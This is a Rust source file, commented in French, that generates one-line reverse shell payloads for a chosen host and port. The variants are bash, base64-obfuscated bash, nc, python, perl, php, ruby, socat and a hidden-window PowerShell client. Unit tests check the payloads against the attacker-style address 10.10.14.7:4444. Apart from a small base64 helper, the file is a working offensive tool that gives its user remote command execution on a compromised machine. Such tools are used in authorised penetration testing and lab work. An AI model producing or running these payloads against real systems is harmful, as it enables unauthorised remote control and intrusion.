//! Reverse shells en une ligne et encapsulation base64.

pub struct Shell {
    pub label: &'static str,
    pub command: String,
}

pub fn generate(lhost: &str, lport: u16) -> Vec<Shell> {
    vec![
        Shell {
            label: "bash",
            command: format!("bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"),
        },
        Shell {
            label: "bash (base64)",
            command: format!(
                "echo {} | base64 -d | bash",
                base64(format!("bash -i >& /dev/tcp/{lhost}/{lport} 0>&1").as_bytes())
            ),
        },
        Shell {
            label: "sh + nc",
            command: format!(
                "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {lhost} {lport} > /tmp/f"
            ),
        },
        Shell {
            label: "nc -e",
            command: format!("nc -e /bin/sh {lhost} {lport}"),
        },
        Shell {
            label: "python3",
            command: format!(
                "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"
            ),
        },
        Shell {
            label: "python2",
            command: format!(
                "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"
            ),
        },
        Shell {
            label: "perl",
            command: format!(
                "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'"
            ),
        },
        Shell {
            label: "php",
            command: format!(
                "php -r '$s=fsockopen(\"{lhost}\",{lport});$p=proc_open(\"/bin/sh -i\",array(0=>$s,1=>$s,2=>$s),$x);'"
            ),
        },
        Shell {
            label: "ruby",
            command: format!(
                "ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"{lhost}\",{lport});while(cmd=c.gets);IO.popen(cmd,\"r\"){{|io|c.print io.read}};end'"
            ),
        },
        Shell {
            label: "socat",
            command: format!("socat TCP:{lhost}:{lport} EXEC:/bin/sh,pty,stderr"),
        },
        Shell {
            label: "powershell",
            command: format!(
                "powershell -nop -w hidden -c \"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}};$c.Close()\""
            ),
        },
    ]
}

const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

pub fn base64(data: &[u8]) -> String {
    let mut out = String::with_capacity(data.len().div_ceil(3) * 4);
    for chunk in data.chunks(3) {
        let b = [
            chunk[0],
            *chunk.get(1).unwrap_or(&0),
            *chunk.get(2).unwrap_or(&0),
        ];
        let n = ((b[0] as u32) << 16) | ((b[1] as u32) << 8) | b[2] as u32;
        out.push(ALPHABET[(n >> 18) as usize & 63] as char);
        out.push(ALPHABET[(n >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 {
            ALPHABET[(n >> 6) as usize & 63] as char
        } else {
            '='
        });
        out.push(if chunk.len() > 2 {
            ALPHABET[n as usize & 63] as char
        } else {
            '='
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn base64_vectors() {
        assert_eq!(base64(b""), "");
        assert_eq!(base64(b"f"), "Zg==");
        assert_eq!(base64(b"fo"), "Zm8=");
        assert_eq!(base64(b"foo"), "Zm9v");
        assert_eq!(base64(b"foob"), "Zm9vYg==");
        assert_eq!(base64(b"hello world"), "aGVsbG8gd29ybGQ=");
    }

    fn decode_b64(input: &str) -> Vec<u8> {
        let mut out = Vec::new();
        let mut acc = 0u32;
        let mut bits = 0u32;
        for c in input.bytes() {
            let value = match c {
                b'A'..=b'Z' => c - b'A',
                b'a'..=b'z' => c - b'a' + 26,
                b'0'..=b'9' => c - b'0' + 52,
                b'+' => 62,
                b'/' => 63,
                _ => continue,
            } as u32;
            acc = (acc << 6) | value;
            bits += 6;
            if bits >= 8 {
                bits -= 8;
                out.push((acc >> bits) as u8);
            }
        }
        out
    }

    #[test]
    fn shells_embed_host_and_port() {
        let shells = generate("10.10.14.7", 4444);
        assert!(shells.len() >= 10);
        for shell in &shells {
            let haystack = if shell.label.contains("base64") {
                let payload = shell
                    .command
                    .split_whitespace()
                    .nth(1)
                    .expect("encoded payload");
                String::from_utf8_lossy(&decode_b64(payload)).into_owned()
            } else {
                shell.command.clone()
            };
            assert!(
                haystack.contains("10.10.14.7"),
                "{} misses the host",
                shell.label
            );
        }
        let bash = &shells[0];
        assert_eq!(bash.command, "bash -i >& /dev/tcp/10.10.14.7/4444 0>&1");
        assert!(!shells.iter().any(|s| s.command.ends_with("...")));
    }
}
